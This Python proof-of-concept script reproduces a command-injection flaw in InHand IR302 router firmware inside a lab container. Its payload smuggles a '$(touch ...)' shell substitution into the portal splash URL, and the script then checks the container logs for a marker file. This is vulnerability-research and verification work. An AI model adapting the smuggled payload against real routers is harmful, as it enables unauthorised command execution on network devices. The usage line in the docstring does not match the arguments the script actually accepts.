#!/usr/bin/env python3
"""CVE-2026-142340 -- InHand IR302 < 3.5.120 authenticated command injection
via the portal splash URL.

SUPERSEDED FOR VERDICT PURPOSES -- use cve_2026_142340_e2e.py
=============================================================
This file predates the fix for an nvram defect that made apply.cgi refuse every
write ("the user adm does not have permission to modify the configuration").
That refusal was an empty `adm_users` key, not part of the vulnerability.  With
the privilege table present, POST /apply.cgi accepts `portal_splash_url` and the
whole chain runs, which is what cve_2026_142340_e2e.py demonstrates.

Kept because it isolates the sink cleanly and is still useful when you want to
test /etc/chilli/functions without involving httpd.

SCOPE, STATED UP FRONT
----------------------
This PoC exercises the *injection mechanism*, which is the vulnerability:
a value containing $() that reaches nvram's portal_splash_url is written
unquoted into /etc/chilli/config and executed by this firmware's shell at two
places, both inside /etc/chilli/functions:
    17   [ -f $CHILLI/config ] && . $CHILLI/config
    99   uamserver "$(eval echo $HS_UAMFORMAT)"

It does NOT exercise POST /apply.cgi.  In this image that endpoint answers
"the user adm does not have permission to modify the configuration", so the
nvram value is supplied directly.  The HTTP entry and the sink are therefore
verified separately, not end-to-end.  See LESSONS.md section 9.

Usage: python3 poc.py [--port 18092]
"""
import argparse
import re
import subprocess
import sys
import time

MARK = "/tmp/CVE_2026_142340_PROOF"
PAYLOAD = "$(touch %s)http://splash.example/" % MARK


def docker_logs(name):
    return subprocess.run(["docker", "logs", name], capture_output=True,
                          text=True).stdout + \
           subprocess.run(["docker", "logs", name], capture_output=True,
                          text=True).stderr


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--container", default="inrouter3xx")
    ap.add_argument("--timeout", type=int, default=300)
    args = ap.parse_args()

    print("CVE-2026-142340  InHand IR302 < 3.5.120  portal_splash_url -> RCE")
    print("=" * 72)
    print("payload    : %s" % PAYLOAD)
    print("length     : %d  (setup-portal.jsp:81 checks only 1..1024)" % len(PAYLOAD))

    # The PoC runs inside the guest during boot.  Wait for its marker line.
    deadline = time.time() + args.timeout
    out = ""
    while time.time() < deadline:
        out = docker_logs(args.container)
        if "REPRO_VERDICT:" in out:
            break
        time.sleep(3)

    if "REPRO_VERDICT:" not in out:
        print("\n=== guest console ===")
        print(out[-2000:])
        print("\nREPRO_VERDICT: FAIL (PoC never reported a verdict)")
        return 1

    # Keep the whole guest-side block: the three assertion lines
    # ("source-time exec:", "eval exec:", "control:") sit just BEFORE the
    # verdict line, so truncating at the verdict would cut them off -- which it
    # did on the first run.
    block = out[out.index("== CVE-2026-142340 =="):]
    for line in block.splitlines():
        if "random:" in line:
            continue
        print("  " + line)

    # Assert on the evidence, not on the script's own claim.
    a = re.search(r"source-time exec: (\w+)", block)
    b = re.search(r"eval exec: (\w+)", block)
    # Anchor on the summary line, not the "--- control: ..." heading: the
    # heading's text is "benign", which would be read as the result.
    c = re.search(r"^\s*control: (\w+)\s*$", block, re.M)
    if not (a and b and c):
        print("\nREPRO_VERDICT: FAIL (verdict lines missing)")
        return 1

    print()
    print("  attribution: the marker file %s is created by the firmware's" % MARK)
    print("  own shell while sourcing the generated chilli config; the benign")
    print("  control leaves it absent, so it is not a stray artefact.")

    ok = c.group(1) == "CLEAN" and (a.group(1) == "YES" or b.group(1) == "YES")
    print("\nREPRO_VERDICT: %s (mechanism reproduced; HTTP entry NOT exercised)"
          % ("PASS" if ok else "FAIL"))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
